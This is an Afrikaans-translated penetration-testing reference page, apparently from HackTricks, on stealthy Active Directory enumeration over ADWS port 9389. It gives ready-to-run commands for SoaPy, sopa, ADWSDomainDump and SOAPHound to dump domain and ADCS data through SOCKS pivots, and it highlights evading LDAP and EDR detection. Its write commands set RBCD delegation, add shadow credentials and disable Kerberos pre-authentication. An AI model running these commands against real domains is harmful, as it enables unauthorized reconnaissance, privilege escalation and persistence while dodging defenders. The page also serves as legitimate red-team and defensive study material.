# <span class="translation-source-anchor" id="active-directory-web-services-adws-enumeration--stealth-collection"></span>Active Directory Web Services (ADWS)-enumerasie en stealth-versameling

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="what-is-adws"></span>Wat is ADWS?

Active Directory Web Services (ADWS) is **by verstek op elke domeinbeheerder sedert Windows Server 2008 R2 geaktiveer** en luister op TCP **9389**.  Ondanks die naam is **geen HTTP betrokke nie**.  Die diens stel eerder LDAP-agtige data bloot via ’n stapel eie .NET-frameringsprotokolle:<sup>[[1]](#references)[[6]](#references)[[7]](#references)</sup>

* MC-NBFX → MC-NBFSE → MS-NNS → MC-NMF

Omdat die verkeer binne hierdie binêre SOAP-rame ingekapsuleer is en oor ’n ongebruiklike poort beweeg, is **enumerasie via ADWS baie minder geneig om geïnspekteer, gefiltreer of deur ’n handtekening opgespoor te word as klassieke LDAP/389- en 636-verkeer**.  Vir operateurs beteken dit:<sup>[[1]](#references)[[7]](#references)</sup>

* Meer versteekte verkenning – Blou spanne fokus dikwels op LDAP-navrae.
* Die vryheid om data van **nie-Windows-gashere (Linux, macOS)** in te samel deur 9389/TCP deur ’n SOCKS-instaanbediener te tonnel.
* Dieselfde data wat jy via LDAP sou verkry (gebruikers, groepe, ACL’s, skema, ens.) en die vermoë om **skryfbewerkings** uit te voer (bv. `msDs-AllowedToActOnBehalfOfOtherIdentity` vir **RBCD**).

ADWS-interaksies word oor WS-Enumeration geïmplementeer: elke navraag begin met ’n `Enumerate`-boodskap wat die LDAP-filter/eienskappe definieer en ’n `EnumerationContext`-GUID terugstuur, gevolg deur een of meer `Pull`-boodskappe wat data stroom tot by die bedienerbepaalde resultaatvenster.<sup>[[7]](#references)</sup> Kontekste verval ná ongeveer 30 minute, dus moet nutsmiddels óf resultate bladsy vir bladsy ophaal óf filters verdeel (voorvoegselnavrae per CN) om te voorkom dat die toestand verlore gaan.<sup>[[8]](#references)</sup> Wanneer sekuriteitsbeskrywers aangevra word, spesifiseer die `LDAP_SERVER_SD_FLAGS_OID`-beheer om SACL’s weg te laat, anders laat ADWS eenvoudig die `nTSecurityDescriptor`-kenmerk uit sy SOAP-antwoord weg.

> LET WEL: ADWS word ook deur baie RSAT-GUI-/PowerShell-nutsmiddels gebruik, dus kan die verkeer saamsmelt met wettige administrateuraktiwiteit.

## <span class="translation-source-anchor" id="soapy--native-python-client"></span>SoaPy – Inheemse Python-kliënt

[SoaPy](https://github.com/logangoins/soapy) is ’n **volledige herimplementering van die ADWS-protokolstapel in suiwer Python**.  Dit bou die NBFX/NBFSE/NNS/NMF-rame byte vir byte, waardeur data van Unix-agtige stelsels ingesamel kan word sonder om die .NET-looptyd te gebruik.<sup>[[1]](#references)[[2]](#references)</sup>

### <span class="translation-source-anchor" id="key-features"></span>Sleutelkenmerke

* Ondersteun **roetering deur SOCKS** (nuttig vanaf C2-inplantings).
* Presiese soekfilters, identies aan LDAP `-q '(objectClass=user)'`.
* Gerigte **skryfbewerkings** vir RBCD, SPN’s, rekeningvlae en sleutelaanduidings.<sup>[[2]](#references)</sup>
* SOAPy-uitvoer kan deur **BOFHound** ontleed en in BloodHound ingevoer word.<sup>[[2]](#references)[[3]](#references)</sup>
* `--parse`-vlag om tydstempels / `userAccountControl` leesbaarder te maak wanneer menslike leesbaarheid nodig is.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="targeted-collection-flags--write-operations"></span>Gerigte versamelvlae en skryfbewerkings

SoaPy kom met uitgesoekte skakelaars wat die algemeenste LDAP-soektogtake oor ADWS naboots: `--users`, `--computers`, `--groups`, `--spns`, `--asreproastable`, `--admins`, `--constrained`, `--unconstrained`, `--rbcds`, plus rou `--query`- / `--filter`-opsies vir pasgemaakte data-ophalings. Koppel dit aan skryfbewerkings soos `--rbcd <source>` (stel `msDs-AllowedToActOnBehalfOfOtherIdentity` in), `--spn <service/cn>` (SPN-voorbereiding vir geteikende Kerberoasting) en `--asrep` (skakel `DONT_REQ_PREAUTH` in `userAccountControl` om).<sup>[[2]](#references)</sup>

Voorbeeld van ’n geteikende SPN-soektog wat slegs `samAccountName` en `servicePrincipalName` teruggee:

```bash
SOAPy corp.local/alice:'Winter2025!'@dc01.corp.local \
      --spns -f samAccountName,servicePrincipalName --parse
```

Gebruik dieselfde gasheer/geloofsbriewe om bevindings onmiddellik te bewapen: stort voorwerpe wat reeds vir RBCD opgestel is met `--rbcds`, pas dan `--rbcd add --rbcd-source 'WEBSRV01$' --rbcd-target 'FILE01$'` toe om ’n Resource-Based Constrained Delegation-ketting op te stel (sien [Resource-Based Constrained Delegation](resource-based-constrained-delegation.md) vir die volledige misbruikroete).<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="installation-operator-host"></span>Installasie (operateurgasheer)

Installeer die huidige SOAPy CLI vanaf die stroomop-bewaarplek; die uitvoerbare lêernaam is hooflettergevoelig op Unix-agtige stelsels.<sup>[[2]](#references)[[9]](#references)</sup>

```bash
pipx install git+https://github.com/logangoins/SOAPy
```

### <span class="translation-source-anchor" id="ticket-only-collection-through-a-socks-pivot"></span>Slegs-kaartjie-insameling deur ’n SOCKS-pivot

As ’n vastrapplek ’n Kerberos-kaartjie maar geen gewonetekswagwoord verskaf nie, skakel ’n `.kirbi`-kaartjie om na ’n `ccache` soos beskryf in [Pass the Ticket](pass-the-ticket.md), en wys SOAPy dan na daardie kas. ’n Kaartjie vir die DC se LDAP-diens kan in die gedokumenteerde SOAPy ADWS-werkvloei gebruik word; stuur beide ADWS- en Kerberos-verkeer deur die pivot.<sup>[[9]](#references)</sup>

```bash
KRB5CCNAME=ticket.ccache proxychains4 SOAPy -k \
  corp.local/alice@dc01.corp.local -q '(objectClass=computer)'
```

### <span class="translation-source-anchor" id="shadow-credentials-over-adws"></span>Skadugeloofsbriewe oor ADWS

As die huidige prinsipaal na ’n teikenvoorwerp se `msDS-KeyCredentialLink` kan skryf, kan SOAPy ’n sleutelinligtingstuk via ADWS byvoeg en die ooreenstemmende PFX uitvoer. Teken die teruggestuurde DeviceID aan vir presiese verwydering, eerder as om die hele kenmerk skoon te maak. Gebruik die PFX vir PKINIT soos verduidelik in [Shadow Credentials](acl-persistence-abuse/shadow-credentials.md).<sup>[[10]](#references)</sup>

```bash
SOAPy corp.local/alice:'<PASSWORD>'@dc01.corp.local \
  --shadow-creds add --shadow-target targetuser
# After use, remove only the DeviceID returned by the add action:
SOAPy corp.local/alice:'<PASSWORD>'@dc01.corp.local \
  --shadow-creds remove --shadow-target targetuser --device-id '<DEVICE_ID>'
```

## <span class="translation-source-anchor" id="adwsdomaindump--ldapdomaindump-over-adws-linuxwindows"></span>ADWSDomainDump – LDAPDomainDump oor ADWS (Linux/Windows)

* ’n Vurk van `ldapdomaindump` wat LDAP-navrae met ADWS-oproepe oor TCP/9389 vervang om LDAP-handtekeningopsporings te verminder.
* Voer ’n aanvanklike bereikbaarheidstoets na 9389 uit, tensy `--force` gebruik word (slaan die toets oor as poortskanderings raserig/gefiltreer is).
* Getoets teen Microsoft Defender for Endpoint en CrowdStrike Falcon, met ’n suksesvolle omseiling volgens die README.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="installation"></span>Installasie

```bash
pipx install .
```

### <span class="translation-source-anchor" id="usage"></span>Gebruik

```bash
adwsdomaindump -u 'thewoods.local\mathijs.verschuuren' -p 'password' -n 10.10.10.1 dc01.thewoods.local
```

Tipiese uitvoer teken die 9389-bereikbaarheidstoets, ADWS-binding en begin/einde van die storting aan:

```text
[*] Connecting to ADWS host...
[+] ADWS port 9389 is reachable
[*] Binding to ADWS host
[+] Bind OK
[*] Starting domain dump
[+] Domain dump finished
```

## <span class="translation-source-anchor" id="sopa---a-practical-client-for-adws-in-golang"></span>Sopa - ’n Praktiese kliënt vir ADWS in Golang

Net soos soapy implementeer [sopa](https://github.com/Macmod/sopa) die ADWS-protokolstapel (MS-NNS + MC-NMF + SOAP) in Golang, en bied dit opdragreëlvlae om ADWS-oproepe soos die volgende uit te voer:<sup>[[5]](#references)</sup>

* **Voorwerpsoek en -herwinning** - `query` / `get`
* **Voorwerplewensiklus** - `create [user|computer|group|ou|container|custom]` en `delete`
* **Kenmerkredigering** - `attr [add|replace|delete]`
* **Rekeningbestuur** - `set-password` / `change-password`
* en ander, soos `groups`, `members`, `optfeature`, `info [version|domain|forest|dcs]`, ens.

### <span class="translation-source-anchor" id="protocol-mapping-highlights"></span>Hoogtepunte van protokolkartering

* LDAP-styl-soektogte word uitgereik via **WS-Enumeration** (`Enumerate` + `Pull`) met kenmerkprojeksie, omvangbeheer (Base/OneLevel/Subtree) en paginering.
* Enkelvoorwerp-ophaling gebruik **WS-Transfer** `Get`; kenmerkveranderings gebruik `Put`; skrappings gebruik `Delete`.
* Ingeboude voorwerpskepping gebruik **WS-Transfer ResourceFactory**; pasgemaakte voorwerpe gebruik ’n **IMDA AddRequest** wat deur YAML-sjablone aangedryf word.
* Wagwoordbewerkings is **MS-ADCAP** -aksies (`SetPassword`, `ChangePassword`).<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="unauthenticated-metadata-discovery-mex"></span>Ongemagtigde metadata-ontdekking (mex)

ADWS stel WS-MetadataExchange sonder geloofsbriewe beskikbaar, wat ’n vinnige manier is om blootstelling te bevestig voordat jy aanmeld:<sup>[[5]](#references)</sup>

```bash
sopa mex --dc <DC>
```

### <span class="translation-source-anchor" id="dnsdc-discovery--kerberos-targeting-notes"></span>DNS-/DC-ontdekking en Kerberos-teikennotas

Sopa kan DC’s via SRV oplos as `--dc` weggelaat word en `--domain` verskaf word. Dit raadpleeg die volgende in hierdie volgorde en gebruik die teiken met die hoogste prioriteit:<sup>[[5]](#references)</sup>

```text
_ldap._tcp.<domain>
_kerberos._tcp.<domain>
```

In die praktyk, verkies ’n DC-beheerde resolver om foute in gesegmenteerde omgewings te vermy:

* Gebruik `--dns <DC-IP>` sodat **alle** SRV-/PTR-/voorwaartse opsoeke deur die DC se DNS gaan.
* Gebruik `--dns-tcp` wanneer UDP geblokkeer word of SRV-antwoorde groot is.
* As `--dc` ’n IP-adres is, doen sopa altyd ’n **omgekeerde PTR** -opsoek: die ADWS `wsa:To`-adresfilter vereis ’n FQDN, selfs sonder Kerberos. Verskaf ’n DC-FQDN direk as die omgekeerde sone ontbreek.<sup>[[5]](#references)</sup>

Voorbeeld (IP + Kerberos, DNS deur die DC afgedwing):

```bash
sopa info version --dc 192.168.1.10 --dns 192.168.1.10 -k --domain corp.local -u user -p pass
```

### <span class="translation-source-anchor" id="auth-material-options"></span>Opsies vir verifikasiemateriaal

Benewens gewone tekswagwoorde ondersteun sopa **NT-hashes**, **Kerberos-AES-sleutels**, **ccache** en **PKINIT-sertifikate** (PFX of PEM) vir ADWS-verifikasie. Kerberos word geïmpliseer wanneer `--aes-key`, `-c` (ccache) of sertifikaatgebaseerde opsies gebruik word.<sup>[[5]](#references)</sup>

```bash
# NT hash
sopa --dc <DC> -d <DOMAIN> -u <USER> -H <NT_HASH> query --filter '(objectClass=user)'

# Kerberos ccache
sopa --dc <DC> -d <DOMAIN> -u <USER> -c <CCACHE> info domain
```

### <span class="translation-source-anchor" id="custom-object-creation-via-templates"></span>Pasgemaakte voorwerpskepping via sjablone

Vir arbitrêre voorwerklasse gebruik die `create custom`-opdrag ’n YAML-sjabloon wat met ’n IMDA `AddRequest` gekarteer word:<sup>[[5]](#references)</sup>

* `parentDN` en `rdn` definieer die houer en relatiewe DN.
* `attributes[].name` ondersteun `cn` of name met naamruimtes, soos `addata:cn`.
* `attributes[].type` aanvaar `string|int|bool|base64|hex` of eksplisiete `xsd:*`.
* Moet **nie** `ad:relativeDistinguishedName` of `ad:container-hierarchy-parent` insluit nie; sopa voeg hulle by.
* `hex`-waardes word na `xsd:base64Binary` omgeskakel; gebruik `value: ""` om leë stringe in te stel.

## <span class="translation-source-anchor" id="soaphound--high-volume-adws-collection-windows"></span>SOAPHound – ADWS-versameling met hoë volume (Windows)

[FalconForce SOAPHound](https://github.com/FalconForceTeam/SOAPHound) is ’n .NET-versamelaar wat alle LDAP-interaksies binne ADWS hou en BloodHound v4-versoenbare JSON uitvoer. Dit bou een keer ’n volledige kas van `objectSid`, `objectGUID`, `distinguishedName` en `objectClass` (`--buildcache`), en hergebruik dit dan vir `--bhdump`-, `--certdump`- (ADCS) of `--dnsdump`- (AD-geïntegreerde DNS) deurgange met hoë volume, sodat slegs ongeveer 35 kritieke eienskappe ooit die DC verlaat. AutoSplit (`--autosplit --threshold <N>`) verdeel navrae outomaties volgens CN-voorvoegsel om binne die 30-minute EnumerationContext-uitteltyd in groot woude te bly.<sup>[[8]](#references)</sup>

Tipiese werkvloei op ’n domeingekoppelde operateur-VM:

```powershell
# Build cache (JSON map of every object SID/GUID)
SOAPHound.exe --buildcache -c C:\temp\corp-cache.json

# BloodHound collection in autosplit mode, skipping LAPS noise
SOAPHound.exe -c C:\temp\corp-cache.json --bhdump --autosplit --threshold 1200 --nolaps -o C:\temp\BH-output

# ADCS & DNS enrichment for ESC chains
SOAPHound.exe -c C:\temp\corp-cache.json --certdump -o C:\temp\BH-output
SOAPHound.exe --dnsdump -o C:\temp\dns-snapshot
```

Uitgevoerde JSON pas direk in SharpHound/BloodHound-werkvloeie in—sien [BloodHound-metodologie](bloodhound.md) vir idees oor daaropvolgende grafiekvorming. AutoSplit maak SOAPHound bestand teen foute in woude met miljoene voorwerpe, terwyl die aantal navrae laer bly as met ADExplorer-tipe momentopnames.

## <span class="translation-source-anchor" id="stealth-ad-collection-workflow"></span>Stealth-werkvloei vir AD-versameling

Die volgende werkvloei wys hoe om **domein- en ADCS-voorwerpe** oor ADWS op te som, hulle na BloodHound-JSON om te skakel en sertifikaatgebaseerde aanvalspaaie op te spoor – alles vanaf Linux:

1. **Tonnel 9389/TCP** vanaf die teikennetwerk na jou masjien (bv. via Chisel, Meterpreter, SSH-dinamiese poortaanstuur, ens.). Lei die rou TCP-kliënt deur SOCKS met `proxychains4 SOAPy ...` (stel die SOCKS5-adres in `proxychains4.conf` in); `HTTPS_PROXY` stuur nie hierdie nie-HTTP-protokol deur ’n instaanbediener nie.<sup>[[9]](#references)</sup>

2. **Versamel die worteldomeinvoorwerp:**

```bash
proxychains4 SOAPy ludus.domain/jdoe:'P@ssw0rd'@10.2.10.10 \
      -q '(objectClass=domain)' \
      | tee data/domain.log
```

3. **Versamel ADCS-verwante voorwerpe uit die Configuration NC:**

```bash
proxychains4 SOAPy ludus.domain/jdoe:'P@ssw0rd'@10.2.10.10 \
      -dn 'CN=Configuration,DC=ludus,DC=domain' \
      -q '(|(objectClass=pkiCertificateTemplate)(objectClass=CertificationAuthority)(objectClass=pkiEnrollmentService)(objectClass=msPKI-Enterprise-Oid))' \
      | tee data/adcs.log
```

4. **Skakel om na BloodHound:**

```bash
bofhound -i data --zip   # produces BloodHound.zip
```

5. **Laai die ZIP op** in die BloodHound-GUI en voer cypher-navrae uit, soos `MATCH (u:User)-[:Can_Enroll*1..]->(c:CertTemplate) RETURN u,c` om sertifikaat-eskalasiepaaie (ESC1, ESC8, ens.) bloot te lê.

### <span class="translation-source-anchor" id="writing-msds-allowedtoactonbehalfofotheridentity-rbcd"></span>Skryf na `msDs-AllowedToActOnBehalfOfOtherIdentity` (RBCD)

Met skryftoegang tot die teikenrekenaarvoorwerp, gebruik SOAPy se RBCD-aksie eerder as ’n rou sekuriteitsbeskrywingsstring. Hier is `WEBSRV01$` die beheerde bron en `FILE01$` die teiken waarvan die eienskap verander word.<sup>[[2]](#references)</sup>

```bash
SOAPy ludus.domain/jdoe:'P@ssw0rd'@dc.ludus.domain \
      --rbcd add --rbcd-source 'WEBSRV01$' --rbcd-target 'FILE01$'
```

Gaan voort met die Kerberos S4U-ketting in [Hulpbrongebaseerde Beperkte Delegering](resource-based-constrained-delegation.md).

## <span class="translation-source-anchor" id="tooling-summary"></span>Opsomming van gereedskap

| Doel | Nutsprogram | Notas |
|---------|------|-------|
| ADWS-enumerasie | [SoaPy](https://github.com/logangoins/soapy) | Python, SOCKS, lees/skryf |
| ADWS-dump met hoë volume | [SOAPHound](https://github.com/FalconForceTeam/SOAPHound) | .NET, kas-eerste, BH/ADCS/DNS-modusse |
| BloodHound-invoer | [BOFHound](https://github.com/bohops/BOFHound) | Skakel SoaPy/ldapsearch-logboeke om |
| Sertifikaatkompromittering | [Certipy](https://github.com/ly4k/Certipy) | Kan deur dieselfde SOCKS-instaanbediener gestuur word |
| ADWS-enumerasie en objekveranderings | [sopa](https://github.com/Macmod/sopa) | Generiese kliënt om met bekende ADWS-eindpunte te kommunikeer – maak enumerasie, objekkepping, kenmerkveranderinge en wagwoordveranderings moontlik |



## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [SpecterOps – Maak seker jy gebruik SOAP(y) – ’n operateursgids vir die geheimsinnige versameling van AD-data met ADWS](https://specterops.io/blog/2025/07/25/make-sure-to-use-soapy-an-operators-guide-to-stealthy-ad-collection-using-adws/)
- [2] [SoaPy op GitHub](https://github.com/logangoins/soapy)
- [3] [BOFHound op GitHub](https://github.com/bohops/BOFHound)
- [4] [ADWSDomainDump op GitHub](https://github.com/mverschu/adwsdomaindump)
- [5] [Sopa op GitHub](https://github.com/Macmod/sopa)
- [6] [Microsoft – MC-NBFX-, MC-NBFSE-, MS-NNS-, MC-NMF-spesifikasies](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-nbfx/)
- [7] [IBM X-Force Red – Geheimsinnige enumerasie van Active Directory-omgewings deur ADWS](https://logan-goins.com/2025-02-21-stealthy-enum-adws/)
- [8] [FalconForce – SOAPHound-nutsding om Active Directory-data via ADWS te versamel](https://falconforce.nl/soaphound-tool-to-collect-active-directory-data-via-adws/)
- [9] [SOAPy-wiki – Verkenning](https://github.com/logangoins/SOAPy/wiki/Recon)
- [10] [SOAPy Wiki – Ná-uitbuiting](https://github.com/logangoins/SOAPy/wiki/Post%E2%80%90Exploitation)
{{#include ../../banners/hacktricks-training.md}}
